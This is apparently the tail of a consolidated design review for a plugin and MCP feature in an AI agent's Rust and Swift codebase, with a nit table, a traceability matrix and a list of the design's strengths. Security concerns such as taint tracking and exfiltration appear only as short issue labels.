| N10 | comprehension | L152, L411, L462-464 | Undefined terms (skein blast radii, testteeth, EVE, genesis, C3.B5, C1 registry, HUB-3, G0, G1); add one-liners or links. |
| N11 | comprehension | M10 L482 | Which units are built/dropped under each OQ1 answer. |
| N12 | design, codebase | L102, L174 | Refusing symlinks rejects Homebrew binaries; resolve and pin target; flag interpreters ("arguments not pinned"). |
| N13 | design | L226, OQ5 | Catalog refetch cadence unstated; apply OQ5 and log in egress ledger. |
| N14 | zoom-out | L156-160, L226 | Registry `updated_since` merge, page/entry caps, commit-SHA labelling are more than v1 needs. |
| N15 | zoom-out | L432-442 | Pseudocode is implementation detail and hides B1; replace with one sentence once B1 is fixed. |
| N16 | codebase | L266 | `Agent.tainted` at `agent.rs:236` is `Session.tainted`; live flag is `ToolCtx.tainted`. |
| N17 | codebase | L158, L259 | `web.rs:53` is the guard; `PublicOnlyResolver` at `:55`; a trusted system proxy disables it (`:47-56`); ledger written by `note_web`/`note_network`. |
| N18 | codebase | L193ff | Vault key `mcp_env:{server}:{VAR}` departs from `connector_{id}_api_key` style (`connectors.rs:247`). |
| N19 | codebase, impl-readiness | L425 | `PluginsConfig` must be added to `Config` and its hand-written `Default` (`config.rs:308-319`); `source` default is `""` not `manual`; env vs secret_env name collision rule. |
| N20 | impl-readiness | L413 vs L418 | Pre-step creates `src/market/mod.rs` vs "Create" in item 1. |
| N21 | impl-readiness, comprehension | M13 L485 | `test_` underscore grep vs repo's camelCase XCTest names; state test locations and `swift test list` format. |
| N22 | impl-readiness | M14 L486 | Confirm `testteeth` CLI flags used in the check. |

---

## Traceability Matrix

| ID | zoom-out | comprehension | design | structural | impl-readiness | codebase |
|---|---|---|---|---|---|---|
| B1 callTool synthetic name | #1 | #3, #7, #23 | #1 | #11 | B2 | B2 |
| B2 Ask has no mechanism | #3 | #1 | #4 | #10 | B1 | B1 |
| B3 Taint timing / laundering | #2 | #5 | #3 | — | B3 | B3 |
| B4 Script ABI | — | #2 | — | — | — | (engine facts) |
| M1 Tool text reaches model | #8 | — | #8 | #3 | M-h | M-11 |
| M2 callTool reach / recursion | #15 | #6 | #7 | — | M-g | — |
| M3 Clean-run exfiltration | — | — | #2 | #4 | — | — |
| M4 Limits / budget | — | #8 | #5 | #12 | N4, N6 | N-12 |
| M5 Engine crash | — | — | #6 | — | — | — |
| M6 Package pin | #6 | #10, #11 | #9 | #5 | M-c | N-6 |
| M7 OCI | #9 | #12 | #10 | #8 | M-e | M-3 |
| M8 Argv injection / args | — | #12 | #10 | — | — | — |
| M9 Seatbelt profile | — | #18 | #11 | #8 | M-e | M-1, M-2, M-4 |
| M10 Privileged vs owner clicks | #5 | — | — | #1 | — | M-9 |
| M11 Nonce / re-approval binding | #13 | #17 | #21 | #6 | M-d | M-8 |
| M12 Hooks | #4 | #4, #9 | — | — | M-f | M-12 |
| M13 Bundle hash | #10 | #15 | #16 | — | M-i | — |
| M14 Hermes / private helpers | #16 | #14 | #17 | — | M-a | M-5, M-6, N-1, N-2 |
| M15 Work units | #11, #12 | #20, #26 | — | #24 | M-b, M-n, M-o, N2 | — |
| M16 Restart vs live | — | — | — | — | M-m | M-7 |
| M17 State inventory / restore | — | #16 | #13 | #17 | N6 | N-10, N-11 |
| M18 Routes | — | #13, #17 | — | — | M-l | — |
| M19 notify → Telegram | — | — | #14 | — | N12 | M-10 |
| M20 G4 / downgrade | — | #24 | — | #7 | — | — |
| M21 Weakened twins | — | #27 | — | #2, #15 | N8 | — |
| M22 Test seam / fixtures | — | — | — | — | M-j, M-k | N-4 |
| M23 TOCTOU | — | — | #12 | — | — | — |
| M24 Alternatives | — | — | — | #9, #20 | — | — |
| M25 M9 spawn cases | — | #25 | — | — | N9 | N-5 |
| M26 Host API size | #7 | #21 | #15 | #16 | N5 | — |
| Nits N1-N22 | #14, #17, #18 | #19, #22, #29 | #18, #19, #20 | #13, #14, #18-#23 | N1, N3, N7, N10, N11 | N-3, N-4, N-7, N-8, N-9 |

## What the doc gets right (consensus)

* X1 framing is honest: L20, OQ1, Alt B and R1 state plainly what A gives up versus "full access".
* The MCP half reuses existing code well: tool-list pin (`mcp::fingerprint` scheme), hermes-style proposals, `ConnectorCard`, sandbox helpers, `KEPT_KV`. `codebase` confirmed most cited line numbers, including `Policy::decide(&self, &Call, &ToolCtx) -> Verdict` at `permissions.rs:460` and the taint rule at `:505`.
* Verification Plan names testteeth and correctly says genesis does not apply.
* Registry/listing text: no current tool reads `~/.heron` (Refused, `permissions.rs:1103`), so the only paths to a model are tool descriptions (M1) and `notify` (M19).
